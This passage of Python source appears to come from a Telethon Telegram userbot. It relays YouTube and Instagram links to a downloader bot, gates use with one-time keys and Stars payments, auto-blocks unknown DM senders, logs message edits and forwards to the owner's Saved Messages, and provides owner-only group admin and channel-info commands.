                        # Collect all button texts for debugging
                        for row in buttons:
                            for btn in row:
                                btn_text = getattr(btn, "text", "") or ""
                                button_texts.append(btn_text.lower())
                        
                        print(f"[YT] Found buttons: {button_texts}")
                        
                        # Check if these are quality buttons (look for p suffix like 360p, 480p, etc.)
                        has_quality = any(
                            any(q in bt for q in ["360p", "480p", "420p", "720p", "1080p", "240p", "144p"])
                            for bt in button_texts
                        )
                        
                        if has_quality:
                            quality_msg = msg
                            print(f"[YT] Quality message found with buttons: {button_texts}")
                            break
                
                except asyncio.TimeoutError:
                    print("[YT] Timeout waiting for response, checking collected messages...")
                    # Check if we already have quality message
                    if quality_msg:
                        break
                    continue

            if not quality_msg:
                print("[YT] No quality message found, checking all collected messages again...")
                # Second pass - check all collected messages more carefully
                for msg in all_messages:
                    if getattr(msg, "buttons", None):
                        buttons = msg.buttons
                        for row in buttons:
                            for btn in row:
                                btn_text = getattr(btn, "text", "").lower()
                                if any(q in btn_text for q in ["360", "480", "420", "720", "1080", "quality", "mp4"]):
                                    quality_msg = msg
                                    print(f"[YT] Found quality message on second pass")
                                    break
                            if quality_msg:
                                break
                    if quality_msg:
                        break

            if not quality_msg:
                await safe_edit(anchor, "❌ Could not find quality options. Bot may be down or changed format.")
                stop_event.set()
                return

            # Now click the quality button - prefer 360p or 420p
            await safe_edit(anchor, "🟨 Selecting quality...")
            clicked = False
            button_click_timestamp = time.time()
            selected_quality = None

            try:
                buttons = quality_msg.buttons
                
                # Priority order: 360p > 420p > 480p > first available
                priority_qualities = ["360p", "420p", "480p"]
                
                print(f"[YT] Attempting to click quality button...")
                
                # Try each priority quality
                for target_quality in priority_qualities:
                    if clicked:
                        break
                    
                    for row_idx, row in enumerate(buttons):
                        if clicked:
                            break
                        for col_idx, btn in enumerate(row):
                            btn_text = getattr(btn, "text", "") or ""
                            btn_text_lower = btn_text.lower()
                            
                            # Check if this button matches our target quality
                            if target_quality in btn_text_lower:
                                print(f"[YT] Found {target_quality} button: '{btn_text}' at position [{row_idx}][{col_idx}]")
                                
                                # Try multiple clicking methods
                                click_success = False
                                
                                # Method 1: Click by position
                                try:
                                    await quality_msg.click(row_idx, col_idx)
                                    click_success = True
                                    print(f"[YT] Clicked by position successfully")
                                except Exception as e1:
                                    print(f"[YT] Click by position failed: {e1}")
                                    
                                    # Method 2: Click by button object
                                    try:
                                        await btn.click()
                                        click_success = True
                                        print(f"[YT] Clicked button object successfully")
                                    except Exception as e2:
                                        print(f"[YT] Click button object failed: {e2}")
                                        
                                        # Method 3: Click by callback data
                                        try:
                                            if hasattr(btn, 'data') and btn.data:
                                                await quality_msg.click(data=btn.data)
                                                click_success = True
                                                print(f"[YT] Clicked by data successfully")
                                        except Exception as e3:
                                            print(f"[YT] Click by data failed: {e3}")
                                
                                if click_success:
                                    clicked = True
                                    selected_quality = target_quality
                                    button_click_timestamp = time.time()
                                    print(f"[YT] Successfully selected {selected_quality}")
                                    break

                if not clicked:
                    # Fallback: try to click any button with quality indicator
                    print("[YT] Fallback: trying any quality button...")
                    for row_idx, row in enumerate(buttons):
                        if clicked:
                            break
                        for col_idx, btn in enumerate(row):
                            btn_text = getattr(btn, "text", "").lower()
                            if any(q in btn_text for q in ["p", "360", "480", "420"]):
                                try:
                                    await quality_msg.click(row_idx, col_idx)
                                    clicked = True
                                    selected_quality = btn_text
                                    button_click_timestamp = time.time()
                                    print(f"[YT] Fallback click successful: {btn_text}")
                                    break
                                except Exception:
                                    pass

                if not clicked:
                    await safe_edit(anchor, "❌ Could not click quality button. Please try again.")
                    stop_event.set()
                    return

            except Exception as e:
                print(f"[YT] Exception during button clicking: {e}")
                await safe_edit(anchor, f"❌ Failed to select quality: {e}")
                stop_event.set()
                return

            # Update status with selected quality
            if selected_quality:
                await safe_edit(anchor, f"🟢 Selected {selected_quality.upper()}, waiting for video...")

            await asyncio.sleep(3)  # Wait for bot to process

            # Now wait for the actual video file (only accept videos sent AFTER button click)
            print("[YT] Waiting for video file...")
            media_msg = None
            end_deadline = time.time() + 180  # 3 minutes timeout

            while time.time() < end_deadline:
                try:
                    m = await conv.get_response(timeout=20)

                    # Only consider messages sent AFTER button click
                    if hasattr(m, 'date') and m.date.timestamp() > button_click_timestamp:
                        if getattr(m, "media", None):
                            media = m.media

                            # Check if it's a video document
                            if hasattr(media, "document"):
                                doc = media.document
                                if hasattr(doc, "mime_type") and "video" in doc.mime_type:
                                    media_msg = m
                                    print(f"[YT] Video received! Size: {doc.size if hasattr(doc, 'size') else 'unknown'}")
                                    break
                            # Or if it's a video message
                            elif hasattr(media, "video"):
                                media_msg = m
                                print(f"[YT] Video message received!")
                                break

                except asyncio.TimeoutError:
                    continue

            if not media_msg:
                await safe_edit(anchor, "🟥 Bot didn't send video file in time.")
                stop_event.set()
                return

            stop_event.set()
            await asyncio.sleep(0)
            await safe_edit(anchor, f"{GREEN} Video downloaded!\n{'█'*20}\n{CHECK} Sending file…")

            # Send the video to owner
            print("[YT] Sending video to owner...")
            sent = await user_event.reply(file=media_msg.media)
            print("[YT] Video sent successfully!")

            # Archive the bot chat
            try:
                bot_entity = await client.get_entity(YTDL_BOT)
                await client.edit_folder(bot_entity, folder=1)
                print("[YT] Bot chat archived")
            except Exception as e:
                print(f"[YT] Could not archive YouTube bot: {e}")

        except Exception as e:
            print(f"[YT] Exception in relay_ytdl_360p: {e}")
            with contextlib.suppress(Exception):
                await safe_edit(anchor, f"❌ Download failed: {e}")
            stop_event.set()
        finally:
            with contextlib.suppress(Exception):
                await anim_task

async def prompt_and_validate_key(event, uid: int, timeout_sec: int = 60) -> bool:
    # Check if this is the owner - owner doesn't need keys
    if uid == owner_id:
        return True

    keys = load_ytkeys()
    keys = clean_expired_ytkeys(keys)
    save_ytkeys(keys)
    rec = keys.get(str(uid))
    if not (rec and not rec.get("used")):
        await event.reply(
            "🟥🟨🟩 A one-time key is required.\n"
            f"Ask @{OWNER_USERNAME} to reply `/key` to any of your messages to get one.\n"
            "Then send your key when prompted."
        )
        return False

    async with client.conversation(uid, timeout=timeout_sec) as conv:
        await conv.send_message("🔑 Please send your 8-character key within 60 seconds.")
        try:
            resp = await conv.get_response()
        except asyncio.TimeoutError:
            await conv.send_message("🟥 Key entry timed out. Send the link again to retry.")
            return False

        key_text = (resp.raw_text or "").strip().upper()
        if not re.fullmatch(r"[A-Z0-9]{8}", key_text):
            await conv.send_message("🟥 Invalid key format. Expected 8 letters/digits.")
            return False

        if key_text != str(rec.get("key", "")).upper():
            await conv.send_message("🟥 Key does not match. Request a new one or try again.")
            return False

        rec["used"] = True
        keys[str(uid)] = rec
        save_ytkeys(keys)

        # Send confirmation that key was accepted
        await conv.send_message("✅ Key validated successfully! Starting download...")
        return True

# ====== Auto-replies with strict DM gate + YT flow ======
async def dm_check_and_reply(event: events.NewMessage.Event):
    sender = await event.get_sender()
    if getattr(sender, "bot", False):
        return
    uid = int(sender.id)

    # Check if this is the owner
    is_owner_user = (uid == owner_id)

    # Check Telegram Stars payment requirement (only for non-owner, non-approved users)
    if not is_owner_user and uid not in approved_ids:
        stars_settings = load_stars_settings()
        if stars_settings.get("enabled", False):
            # Check if user has paid
            if not check_user_payment(uid):
                # User hasn't paid, send payment requirement message
                amount = stars_settings.get("amount", 1)
                owner_username = getattr(sender, "username", None)
                payment_msg = get_stars_payment_message(amount, owner_username)
                
                try:
                    await event.reply(payment_msg)
                    print(f"⭐ Payment required from user {uid} - {amount} stars")
                except Exception as e:
                    print(f"⚠️ Failed to send payment message to {uid}: {e}")
                
                # Block and delete message
                try:
                    peer = await client.get_input_entity(uid)
                    await client(functions.contacts.BlockRequest(id=peer))
                    await client(functions.messages.DeleteHistoryRequest(
                        peer=peer,
                        max_id=0,
                        revoke=True
                    ))
                    print(f"🚫 Blocked unpaid user: {uid}")
                except Exception as e:
                    print(f"⚠️ Failed to block user {uid}: {e}")
                
                return
            else:
                # User has paid, increment message count
                increment_message_count(uid)
                print(f"✅ Paid user {uid} sent message")

    # Strict: unknown senders are blocked and wiped immediately (except owner)
    # ⚙️ ye part ab toggleable hai AUTO_BLOCK_UNKNOWN_DMS se
    if AUTO_BLOCK_UNKNOWN_DMS and (not is_owner_user) and uid not in approved_ids:
        try:
            # Get the peer for blocking - use the sender directly
            peer = await client.get_input_entity(uid)

            # Block the user immediately
            try:
                await client(functions.contacts.BlockRequest(id=peer))
                print(f"🚫 Blocked unknown user: {uid}")
            except Exception as e:
                print(f"⚠️ Failed to block user {uid}: {e}")

            # Delete message history from both sides
            try:
                await client(functions.messages.DeleteHistoryRequest(
                    peer=peer,
                    max_id=0,
                    revoke=True
                ))
                print(f"🗑️ Deleted chat history with user: {uid}")
            except errors.FloodWaitError as e:
                print(f"⏳ Flood wait {e.seconds}s, retrying delete...")
                await asyncio.sleep(e.seconds + 1)
                try:
                    await client(functions.messages.DeleteHistoryRequest(
                        peer=peer,
                        max_id=0,
                        revoke=True
                    ))
                    print(f"🗑️ Successfully deleted chat history with user: {uid}")
                except Exception as e2:
                    print(f"⚠️ Failed to delete history after retry: {e2}")
            except Exception as e:
                print(f"⚠️ Failed to delete history: {e}")

        except Exception as e:
            print(f"❌ Error handling unknown user {uid}: {e}")

        # Important: Return early to prevent any further processing
        return

    # Check for YouTube/Instagram URLs
    raw_text = event.raw_text or ""
    urls = re.findall(r"(https?://[^\s]+)", raw_text)
    yt_url = next((u for u in urls if is_youtube(u)), None)
    ig_url = next((u for u in urls if is_instagram(u)), None)

    if yt_url:
        # Check key validation (owner will automatically pass)
        ok = await prompt_and_validate_key(event, uid)
        if not ok:
            return
        await relay_ytdl_360p(event, yt_url)
        return

    if ig_url:
        # Check key validation (owner will automatically pass)
        ok = await prompt_and_validate_key(event, uid)
        if not ok:
            return
        await relay_instagram_download(event, ig_url)
        return

    # Only show status messages for non-owners or if no media links
    if not is_owner_user:
        # Check if auto-response is disabled
        if not AUTO_RESPONSE_ENABLED:
            return
        
        # Check if user manually deleted our previous message
        if event.chat_id in deleted_message_chats:
            return
        
        if within_active_window(event.chat_id):
            return

        now = time.time()
        
        # Check for scheduled message first
        scheduled_msg = get_scheduled_message(uid)
        if scheduled_msg:
            try:
                sent_msg = await event.respond(scheduled_msg)
                sent_message_tracker[event.chat_id] = sent_msg.id
                dm_reply_last[event.chat_id] = now
            except Exception:
                pass
            return

        # Check if we should send status notification (10-minute cooldown)
        if now - status_notification_last.get(event.chat_id, 0.0) < STATUS_NOTIFICATION_COOLDOWN:
            return

        try:
            pre = await event.respond(status_check_frame(0))
            await asyncio.sleep(ANIM_STEP_DELAY)
            result = await safe_edit(pre, status_check_frame(50))
            if result is None:  # Message was deleted
                deleted_message_chats.add(event.chat_id)
                return
            await asyncio.sleep(ANIM_STEP_DELAY)
            result = await safe_edit(pre, status_check_frame(100))
            if result is None:  # Message was deleted
                deleted_message_chats.add(event.chat_id)
                return
            await asyncio.sleep(0.2)
            try:
                await pre.delete()
            except:
                pass
        except errors.MessageDeletedError:
            deleted_message_chats.add(event.chat_id)
            return
        except Exception:
            pass

        custom = get_custom(uid)
        try:
            if custom:
                sent_msg = await event.respond(custom)
            else:
                sent_msg = await event.respond(current_status_text())
            
            # Track sent message to detect manual deletion
            sent_message_tracker[event.chat_id] = sent_msg.id
        except Exception:
            pass

        # Update both cooldowns
        dm_reply_last[event.chat_id] = now
        status_notification_last[event.chat_id] = now

async def group_media_flow(event: events.NewMessage.Event) -> bool:
    raw_text = event.raw_text or ""
    urls = re.findall(r"(https?://[^\s]+)", raw_text)
    yt_url = next((u for u in urls if is_youtube(u)), None)
    ig_url = next((u for u in urls if is_instagram(u)), None)

    if not (yt_url or ig_url):
        return False

    sender = await event.get_sender()
    uid = int(sender.id)

    # Check key validation (owner will automatically pass)
    ok = await prompt_and_validate_key(event, uid)
    if not ok:
        return True

    if yt_url:
        await relay_ytdl_360p(event, yt_url)
    elif ig_url:
        await relay_instagram_download(event, ig_url)

    return True

async def group_check_and_reply(event: events.NewMessage.Event):
    did = await group_media_flow(event)
    if did:
        return
    
    # Check if auto-response is disabled
    if not AUTO_RESPONSE_ENABLED:
        return
    
    # Check if user manually deleted our previous message
    if event.chat_id in deleted_message_chats:
        return

    if within_active_window(event.chat_id):
        return

    mentioned = getattr(event.message, "mentioned", False)
    is_reply = event.is_reply
    reply_to_self = False

    if is_reply:
        try:
            original = await event.get_reply_message()
            reply_to_self = bool(original and original.out)
        except Exception:
            reply_to_self = False

    if not (mentioned or reply_to_self):
        return

    now = time.time()
    
    # Check if we should send status notification (10-minute cooldown)
    if now - status_notification_last.get(event.chat_id, 0.0) < STATUS_NOTIFICATION_COOLDOWN:
        return

    uid = None
    try:
        sender = await event.get_sender()
        uid = int(sender.id)
    except Exception:
        pass

    try:
        pre = await event.reply("🟨 Checking status…")
        await asyncio.sleep(ANIM_STEP_DELAY)

        custom = get_custom(uid) if uid else None
        if custom:
            result = await safe_edit(pre, custom)
        else:
            result = await safe_edit(pre, current_status_text())
        
        if result is None:  # Message was deleted
            deleted_message_chats.add(event.chat_id)
            return
        
        # Track sent message to detect manual deletion
        sent_message_tracker[event.chat_id] = pre.id
    except errors.MessageDeletedError:
        deleted_message_chats.add(event.chat_id)
        return
    except Exception:
        pass

    # Update both cooldowns
    group_reply_last[event.chat_id] = now
    status_notification_last[event.chat_id] = now

# ENABLED: Incoming handler for auto-block DMs and group replies
@client.on(events.NewMessage(incoming=True))
async def inbound_handler(event: events.NewMessage.Event):
    # Track online time when user sends a message (they are obviously online!)
    try:
        sender = await event.get_sender()
        if sender and not getattr(sender, 'bot', False):
            add_user_online_time(
                sender.id,
                getattr(sender, 'username', None),
                getattr(sender, 'first_name', None),
                getattr(sender, 'last_name', None)
            )
    except Exception as e:
        print(f"Error tracking online time in inbound: {e}")
    
    # Handle private messages (DMs)
    if event.is_private:
        print(f"📨 Received DM from user: {event.sender_id}")
        
        # NEW: Track DM message for deletion/edit monitoring
        try:
            sender = await event.get_sender()
            if sender and not getattr(sender, 'bot', False):
                message_text = event.message.text or ""
                has_media = bool(event.message.media)
                
                track_dm_message(
                    sender.id,
                    getattr(sender, 'username', None),
                    getattr(sender, 'first_name', None),
                    getattr(sender, 'last_name', None),
                    event.message.id,
                    message_text,
                    has_media
                )
                print(f"✅ DM tracked: User {sender.id}, Message ID {event.message.id}")
        except Exception as e:
            print(f"Error tracking DM message: {e}")
        
        await dm_check_and_reply(event)
    # Handle group/channel messages
    elif is_group_context(event):
        await group_check_and_reply(event)


# ====== NEW: DM Message Edit Detection ======
@client.on(events.MessageEdited(incoming=True))
async def dm_edit_detection_handler(event: events.MessageEdited.Event):
    """
    Detect when user edits a message in DM
    Send silent notification to Saved Messages
    """
    try:
        # Only handle DMs
        if not event.is_private:
            return
        
        sender = await event.get_sender()
        if not sender or getattr(sender, 'bot', False):
            return
        
        # Get history to find original message
        history = load_dm_message_history()
        user_key = str(sender.id)
        
        if user_key not in history:
            return
        
        # Find original message
        original_msg = None
        for msg in history[user_key]["messages"]:
            if msg["message_id"] == event.message.id:
                original_msg = msg
                break
        
        if not original_msg:
            return
        
        original_text = original_msg["text"]
        edited_text = event.message.text or "[Media/No text]"
        
        # Check if text actually changed
        if original_text == edited_text:
            return
        
        # Update message in history
        original_msg["text"] = edited_text
        original_msg["edited"] = True
        original_msg["original_text"] = original_text
        original_msg["edit_timestamp"] = time.time()
        original_msg["edit_time"] = time.strftime("%Y-%m-%d %H:%M:%S", time.localtime())
        save_dm_message_history(history)
        
        # Send silent notification to Saved Messages
        user_name = f"{sender.first_name or ''} {sender.last_name or ''}".strip() or "Unknown"
        username_display = f"@{sender.username}" if sender.username else "No username"
        
        edit_alert = (
            f"📝 **Message Edited in DM**\n"
            f"{'─' * 35}\n\n"
            f"👤 **User:** {user_name}\n"
            f"📱 **Username:** {username_display}\n"
            f"🆔 **User ID:** `{sender.id}`\n"
            f"🔢 **Message ID:** `{event.message.id}`\n\n"
            f"{'─' * 35}\n"
            f"**Original Message:**\n"
            f"{original_text}\n\n"
            f"{'─' * 35}\n"
            f"**Edited To:**\n"
            f"{edited_text}\n\n"
            f"⏰ **Edit Time:** {time.strftime('%Y-%m-%d %H:%M:%S', time.localtime())}"
        )
        
        await client.send_message("me", edit_alert)
        print(f"📝 Edit detected: User {sender.id}, Message ID {event.message.id}")
        
    except Exception as e:
        print(f"Error in edit detection: {e}")


# ====== NEW: DM Message Deletion Detection (for notification deletion tracking) ======
@client.on(events.MessageDeleted)
async def dm_deletion_detection_handler(event: events.MessageDeleted.Event):
    """
    Detect when user deletes a message
    This is for tracking notification deletion attempts
    """
    try:
        # Get chat info
        chat_id = event.chat_id
        if not chat_id:
            return
        
        # Check if this is a DM (private chat)
        try:
            entity = await client.get_entity(chat_id)
            if not isinstance(entity, types.User):
                return
        except:
            return
        
        # Track deleted message IDs
        deleted_ids = event.deleted_ids
        print(f"🗑️ Message(s) deleted in DM: Chat {chat_id}, IDs: {deleted_ids}")
        
        # Note: We'll handle notification deletion separately in the monitoring loop
        
    except Exception as e:
        print(f"Error in deletion detection: {e}")


# ====== NEW: Track Owner's Outgoing Messages (for forward detection) ======
# Store message IDs from owner's private chats to detect forwards
owner_message_tracker = {}  # {message_id: {"chat_id": ..., "text": ..., "timestamp": ...}}

@client.on(events.NewMessage(outgoing=True))
async def track_owner_messages_for_forward(event: events.NewMessage.Event):
    """Track owner's outgoing messages in private chats for forward detection"""
    global SELF_ID, owner_id
    
    try:
        # Only track messages in private chats (DMs)
        if not event.is_private:
            return
        
        # Store message info for forward detection
        owner_message_tracker[event.id] = {
            "chat_id": event.chat_id,
            "text": event.text[:200] if event.text else "[Media/No text]",
            "timestamp": time.time(),
            "has_media": bool(event.media)
        }
        
        # Keep only last 1000 messages to prevent memory issues
        if len(owner_message_tracker) > 1000:
            # Remove oldest entries
            oldest_keys = sorted(owner_message_tracker.keys(), 
                               key=lambda k: owner_message_tracker[k]['timestamp'])[:500]
            for key in oldest_keys:
                del owner_message_tracker[key]
                
    except Exception as e:
        print(f"Error tracking message: {e}")


# ====== NEW: Forward Detection Handler (IMPROVED) ======
@client.on(events.NewMessage(incoming=True))
async def forward_detection_handler(event: events.NewMessage.Event):
    """Detect when someone forwards messages from owner's DM"""
    global SELF_ID, owner_id
    
    try:
        # Check if message has forward header
        if not hasattr(event, 'fwd_from') or not event.fwd_from:
            return
        
        fwd = event.fwd_from
        
        # Debug: Print forward info
        print(f"🔍 Forward detected from: {fwd}")
        
        # Check various forward sources
        original_sender_id = None
        
        # Method 1: Check fwd_from.from_id
        if hasattr(fwd, 'from_id') and fwd.from_id:
            if isinstance(fwd.from_id, PeerUser):
                original_sender_id = fwd.from_id.user_id
            elif hasattr(fwd.from_id, 'user_id'):
                original_sender_id = fwd.from_id.user_id
        
        # Method 2: Check if forwarded from saved messages (your own messages)
        if hasattr(fwd, 'saved_from_peer') and fwd.saved_from_peer:
            if isinstance(fwd.saved_from_peer, PeerUser):
                original_chat_id = fwd.saved_from_peer.user_id
                # If saved from a chat with someone, track it
                if original_chat_id != SELF_ID:
                    print(f"🔍 Message forwarded from saved messages (original chat: {original_chat_id})")
        
        # If message was originally from owner, track it
        if original_sender_id and (original_sender_id == SELF_ID or original_sender_id == owner_id):
            # Get forwarder info
            sender = await event.get_sender()
            if not sender or sender.id == SELF_ID:
                return
            
            forwarder_id = sender.id
            forwarder_username = getattr(sender, 'username', None)
            forwarder_name = f"{getattr(sender, 'first_name', '')} {getattr(sender, 'last_name', '')}".strip() or "Unknown"
            
            # Track online time of forwarder
            add_user_online_time(
                forwarder_id,
                forwarder_username,
                getattr(sender, 'first_name', None),
                getattr(sender, 'last_name', None)
            )
            
            # Get destination chat info
            to_chat_id = event.chat_id
            to_chat_title = "Private Chat"
            
            if event.is_group or event.is_channel:
                try:
                    chat = await event.get_chat()
                    to_chat_title = getattr(chat, 'title', 'Unknown Group')
                except:
                    to_chat_title = "Unknown Group"
            
            # Get message text preview
            message_text = event.text or ""
            
            # Log the forward alert
            add_forward_alert(
                forwarder_id=forwarder_id,
                forwarder_username=forwarder_username,
                forwarder_name=forwarder_name,
                from_chat_id=original_sender_id,
                to_chat_id=to_chat_id,
                to_chat_title=to_chat_title,
                message_text=message_text
            )
            
            # Send real-time notification to owner
            notification_msg = (
                f"🚨 **Forward Alert!**\n"
                f"{'═' * 35}\n\n"
                f"👤 **User:** {forwarder_name}\n"
                f"📱 **Username:** @{forwarder_username if forwarder_username else 'No username'}\n"
                f"🆔 **User ID:** `{forwarder_id}`\n\n"
                f"📍 **Forwarded to:** {to_chat_title}\n"
                f"🆔 **Chat ID:** `{to_chat_id}`\n\n"
                f"💬 **Message Preview:**\n{message_text[:200] if message_text else '[Media/No text]'}\n\n"
                f"{'─' * 35}\n"
                f"⚠️ This user forwarded your message to {'a group/channel' if event.is_group or event.is_channel else 'another chat'}!\n"
                f"🕒 **Time:** {time.strftime('%Y-%m-%d %H:%M:%S')}"
            )
            
            # Send notification to owner in Saved Messages
            await client.send_message('me', notification_msg)
            
            print(f"⚠️ Forward detected! {forwarder_name} forwarded message to {to_chat_title}")
            
    except Exception as e:
        print(f"Error in forward detection: {e}")

# ====== Target user extraction ======
async def get_target_uid(event: events.NewMessage.Event):
    if event.is_reply:
        m = await event.get_reply_message()
        if m and m.sender_id:
            return int(m.sender_id)
    m = re.search(r'@([A-Za-z0-9_]{5,})', event.raw_text or "")
    if m:
        try:
            user = await client.get_entity(m.group(1))
            return int(user.id)
        except Exception:
            return None
    return None

# ====== Group management admin commands ======
@client.on(events.NewMessage(pattern=r'^ban$', outgoing=True))
async def handler_ban(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Banning", 0))
    uid = await get_target_uid(event)
    if not uid:
        await safe_edit(progress, f"{RED} Specify a user by reply or @mention.")
        return
    try:
        await animate_progress(progress, "Banning")
        await client.edit_permissions(event.chat_id, uid, view_messages=False)
        await safe_edit(progress, f"{GREEN} User banned!\n{'█'*20}{CHECK}")
    except Exception as e:
        await safe_edit(progress, f"{RED} Ban failed: {e}")

@client.on(events.NewMessage(pattern=r'^unban$', outgoing=True))
async def handler_unban(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Unbanning", 0))
    uid = await get_target_uid(event)
    if not uid:
        await safe_edit(progress, f"{RED} Specify a user by reply or @mention.")
        return
    try:
        await animate_progress(progress, "Unbanning")
        await client.edit_permissions(event.chat_id, uid, view_messages=True)
        await safe_edit(progress, f"{GREEN} User unbanned!\n{'█'*20}{CHECK}")
    except Exception as e:
        await safe_edit(progress, f"{RED} Unban failed: {e}")

@client.on(events.NewMessage(pattern=r'^mute$', outgoing=True))
async def handler_mute(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Muting", 0))
    uid = await get_target_uid(event)
    if not uid:
        await safe_edit(progress, f"{RED} Specify a user by reply or @mention.")
        return
    try:
        await animate_progress(progress, "Muting")
        await client.edit_permissions(event.chat_id, uid, send_messages=False)
        await safe_edit(progress, f"{GREEN} User muted!\n{'█'*20}{CHECK}")
    except Exception as e:
        await safe_edit(progress, f"{RED} Mute failed: {e}")

@client.on(events.NewMessage(pattern=r'^unmute$', outgoing=True))
async def handler_unmute(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Unmuting", 0))
    uid = await get_target_uid(event)
    if not uid:
        await safe_edit(progress, f"{RED} Specify a user by reply or @mention.")
        return
    try:
        await animate_progress(progress, "Unmuting")
        await client.edit_permissions(event.chat_id, uid, send_messages=True)
        await safe_edit(progress, f"{GREEN} User unmuted!\n{'█'*20}{CHECK}")
    except Exception as e:
        await safe_edit(progress, f"{RED} Unmute failed: {e}")

@client.on(events.NewMessage(pattern=r'^promote$', outgoing=True))
async def handler_promote(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Promoting", 0))
    if not event.is_channel:
        await safe_edit(progress, f"{RED} Promote command only works in supergroups/channels.")
        return
    uid = await get_target_uid(event)
    if not uid:
        await safe_edit(progress, f"{RED} Specify a user by reply or @mention.")
        return
    try:
        await animate_progress(progress, "Promoting")
        is_mega, is_broadcast = await _get_chat_kind(event)
        rights = _admin_rights_for_chat(is_mega, is_broadcast)
        channel = await event.get_input_chat()
        user_inp = await client.get_input_entity(uid)
        await client(functions.channels.EditAdminRequest(channel=channel, user_id=user_inp, admin_rights=rights, rank="Admin"))
        await safe_edit(progress, f"{GREEN} User promoted!\n{'█'*20}{CHECK}")
    except Exception as e:
        await safe_edit(progress, f"{RED} Promote failed: {e}")

@client.on(events.NewMessage(pattern=r'^demote$', outgoing=True))
async def handler_demote(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Demoting", 0))
    if not event.is_channel:
        await safe_edit(progress, f"{RED} Demote command only works in supergroups/channels.")
        return
    uid = await get_target_uid(event)
    if not uid:
        await safe_edit(progress, f"{RED} Specify a user by reply or @mention.")
        return
    try:
        await animate_progress(progress, "Demoting")
        channel = await event.get_input_chat()
        user_inp = await client.get_input_entity(uid)
        rights = types.ChatAdminRights()
        await client(functions.channels.EditAdminRequest(channel=channel, user_id=user_inp, admin_rights=rights, rank=""))
        await safe_edit(progress, f"{GREEN} User demoted!\n{'█'*20}{CHECK}")
    except Exception as e:
        await safe_edit(progress, f"{RED} Demote failed: {e}")

@client.on(events.NewMessage(pattern=r'^leave$', outgoing=True))
async def handler_leave(event):
    if not await is_owner(event) or not is_group_context(event):
        return
    progress = await event.reply(progress_frame("Leaving", 0))
    if not event.is_channel:
        await safe_edit(progress, f"{RED} This command only works in supergroups/channels.")
        return
    try:
        await animate_progress(progress, "Leaving")
        await event.delete()
        await client(functions.channels.LeaveChannelRequest(event.chat_id))
    except Exception as e:
        try:
            await safe_edit(progress, f"{RED} Leave failed: {e}")
        except Exception:
            await client.send_message(event.chat_id, f"{RED} Leave failed: {e}")

# ====== NEW COMMANDS: /fetch and /power ======

@client.on(events.NewMessage(pattern=r'^/fetch\s+(.+)$', outgoing=True))
async def handler_fetch_channel_info(event):
    """
    Fetch detailed information about a channel/group
    Usage: /fetch <channel_link/username/invite_link>
    """
    if not await is_owner(event):
        return
    
    target = event.pattern_match.group(1).strip()
    progress = await event.reply(progress_frame("Fetching channel info", 0))
    
    try:
        await animate_progress(progress, "Fetching")
        
        # Parse different types of inputs
        entity = None
        joined_temp = False
        
        # Try to resolve the entity
        try:
            # Handle invite links
            if "joinchat/" in target or "+/" in target or "t.me/+" in target:
                # Extract hash from invite link
                invite_hash = None
                if "joinchat/" in target:
                    invite_hash = target.split("joinchat/")[-1].split("?")[0]
                elif "+/" in target:
                    invite_hash = target.split("+/")[-1].split("?")[0]
                elif "t.me/+" in target:
                    invite_hash = target.split("t.me/+")[-1].split("?")[0]
                
                if invite_hash:
                    # Check invite link details
                    try:
                        invite_info = await client(functions.messages.CheckChatInviteRequest(hash=invite_hash))
                        
                        # If already in chat
                        if hasattr(invite_info, 'chat'):
                            entity = invite_info.chat
                        else:
                            # Need to join first
                            result = await client(functions.messages.ImportChatInviteRequest(hash=invite_hash))
                            if hasattr(result, 'chats') and result.chats:
                                entity = result.chats[0]
                                joined_temp = True
                    except errors.UserAlreadyParticipantError:
                        # Already member, get from dialogs
                        async for dialog in client.iter_dialogs():
                            if hasattr(dialog.entity, 'username'):
                                continue
                            entity = dialog.entity
                            break
                    except Exception as e:
                        await safe_edit(progress, f"{RED} Failed to join via invite link: {e}")
                        return
            else:
                # Try username or ID
                entity = await client.get_entity(target)
        
        except Exception as e:
            await safe_edit(progress, f"{RED} Could not find channel/group: {e}")
            return
        
        # Get full channel information
        if entity:
            try:
                # Get full channel details
                if hasattr(entity, 'id'):
                    full_channel = await client(functions.channels.GetFullChannelRequest(channel=entity))
                    full_info = full_channel.full_chat
                    chat_info = full_channel.chats[0]
                    
                    # Determine type
                    if hasattr(chat_info, 'broadcast'):
                        chat_type = "📢 Channel" if chat_info.broadcast else "👥 Group/Supergroup"
                    else:
                        chat_type = "👥 Group"
                    
                    # Get creator/owner information
                    creator_id = None
                    creator_username = None
                    creator_name = None
                    
                    try:
                        # Get participants to find creator
                        async for participant in client.iter_participants(entity, filter=types.ChannelParticipantsAdmins):
                            if isinstance(participant.participant, types.ChannelParticipantCreator):
                                creator_id = participant.id
                                creator_username = participant.username if hasattr(participant, 'username') else None
                                creator_name = participant.first_name or ""
                                if hasattr(participant, 'last_name') and participant.last_name:
                                    creator_name += f" {participant.last_name}"
                                break
                    except Exception:
                        # Try alternative method
                        try:
                            participants = await client(functions.channels.GetParticipantsRequest(
                                channel=entity,
                                filter=types.ChannelParticipantsAdmins(),
                                offset=0,
                                limit=100,
                                hash=0
                            ))
                            for participant in participants.participants:
                                if isinstance(participant, types.ChannelParticipantCreator):
                                    creator_id = participant.user_id
                                    # Get user details
                                    for user in participants.users:
                                        if user.id == creator_id:
                                            creator_username = user.username if hasattr(user, 'username') else None
                                            creator_name = user.first_name or ""
                                            if hasattr(user, 'last_name') and user.last_name:
                                                creator_name += f" {user.last_name}"
                                            break
                                    break
                        except Exception:
                            pass
                    
                    # Prepare output
                    output = f"{GREEN} 🎯 **Channel/Group Information**\n"
                    output += f"{'═' * 40}\n\n"
                    
                    output += f"📋 **Title:** {chat_info.title}\n"
                    output += f"🆔 **ID:** `{chat_info.id}`\n"
                    
                    if hasattr(chat_info, 'username') and chat_info.username:
                        output += f"👤 **Username:** @{chat_info.username}\n"
                    else:
                        output += f"👤 **Username:** Private (No username)\n"
                    
                    output += f"🏷️ **Type:** {chat_type}\n"
                    
                    # Creator info
                    if creator_id:
                        output += f"\n👑 **Creator/Owner:**\n"
                        output += f"   • **User ID:** `{creator_id}`\n"
